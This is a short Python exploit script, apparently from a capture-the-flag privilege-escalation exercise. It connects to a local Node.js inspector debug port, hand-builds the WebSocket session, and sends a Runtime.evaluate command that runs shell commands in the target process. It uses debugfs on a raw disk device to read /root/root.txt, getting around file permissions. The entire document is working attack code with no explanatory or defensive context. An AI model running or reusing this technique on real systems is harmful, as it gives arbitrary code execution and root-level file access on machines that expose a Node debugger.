import socket, base64, os, json, struct, urllib.request

# 1. Ask the inspector's HTTP side for its live debug session (UUID changes each restart)
info = json.load(urllib.request.urlopen('http://127.0.0.1:9229/json/list'))
path = info[0]['webSocketDebuggerUrl'].split('127.0.0.1:9229',1)[1]

# 2. Open a raw socket and do the WebSocket upgrade handshake by hand
s = socket.create_connection(('127.0.0.1', 9229))
key = base64.b64encode(os.urandom(16)).decode()
s.send(("GET %s HTTP/1.1\r\nHost: 127.0.0.1:9229\r\nUpgrade: websocket\r\n"
        "Connection: Upgrade\r\nSec-WebSocket-Key: %s\r\n"
        "Sec-WebSocket-Version: 13\r\n\r\n" % (path, key)).encode())
r = b""
while b"\r\n\r\n" not in r: r += s.recv(4096)

# 3. Frame + mask an outgoing text message (client frames must be masked)
def send(msg):
    d = msg.encode(); m = os.urandom(4); n = len(d); h = b'\x81'
    if n < 126: h += bytes([0x80|n])
    elif n < 65536: h += bytes([0x80|126]) + struct.pack('>H', n)
    else: h += bytes([0x80|127]) + struct.pack('>Q', n)
    s.send(h + m + bytes(b ^ m[i%4] for i, b in enumerate(d)))

# 4. Read + unframe an incoming message (server frames are not masked)
def recv():
    h = s.recv(2); n = h[1] & 0x7f
    if n == 126: n = struct.unpack('>H', s.recv(2))[0]
    elif n == 127: n = struct.unpack('>Q', s.recv(8))[0]
    buf = b""
    while len(buf) < n: buf += s.recv(n - len(buf))
    return buf.decode(errors='replace')

# 5. Tell the debugger to evaluate JS in the target process — this is the code-exec primitive
expr = "process.mainModule.require('child_process').execSync('debugfs -R \"cat /root/root.txt\" /dev/nvme0n1p1 2>/dev/null').toString()"
send(json.dumps({"id":1,"method":"Runtime.evaluate",
                 "params":{"expression":expr,"returnByValue":True}}))
for _ in range(4): print(recv())
